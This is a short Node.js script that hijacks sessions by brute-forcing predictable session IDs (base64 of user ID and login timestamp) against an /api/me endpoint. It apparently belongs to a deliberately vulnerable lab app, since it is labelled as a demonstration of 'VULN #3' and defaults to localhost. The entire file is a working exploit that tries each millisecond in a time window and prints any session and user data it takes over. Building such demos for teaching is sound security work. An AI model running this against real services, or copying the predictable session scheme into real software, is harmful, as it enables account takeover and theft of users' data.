// Session hijack via predictable id. Demonstrates VULN #3.
// Strategy: session id = base64(`${userId}.${Date.now()}`). Knowing the
// approximate login time + userId, brute force the millisecond.
const BASE = process.env.BASE_URL ?? "http://localhost:3000";
const userId = parseInt(process.argv[2] ?? "2", 10); // alice = id 2 by default seed
const windowMs = parseInt(process.argv[3] ?? "60000", 10);

console.log(`[hijack] userId=${userId} window=${windowMs}ms (back from now)`);

async function main() {
  const now = Date.now();
  let tried = 0;

  for (let t = now; t > now - windowMs; t--) {
    tried++;
    const candidate = Buffer.from(`${userId}.${t}`).toString("base64");
    const r = await fetch(`${BASE}/api/me`, {
      headers: { cookie: `sid=${candidate}` },
    });
    if (r.ok) {
      const me = await r.json();
      console.log(`\n  HIT after ${tried} tries`);
      console.log(`     sid=${candidate}`);
      console.log(`     user=${JSON.stringify(me)}`);
      process.exit(0);
    }
    if (tried % 1000 === 0) process.stdout.write(".");
  }
  console.log(`\nno hit in window. try larger window or different userId.`);
  process.exit(1);
}

main();
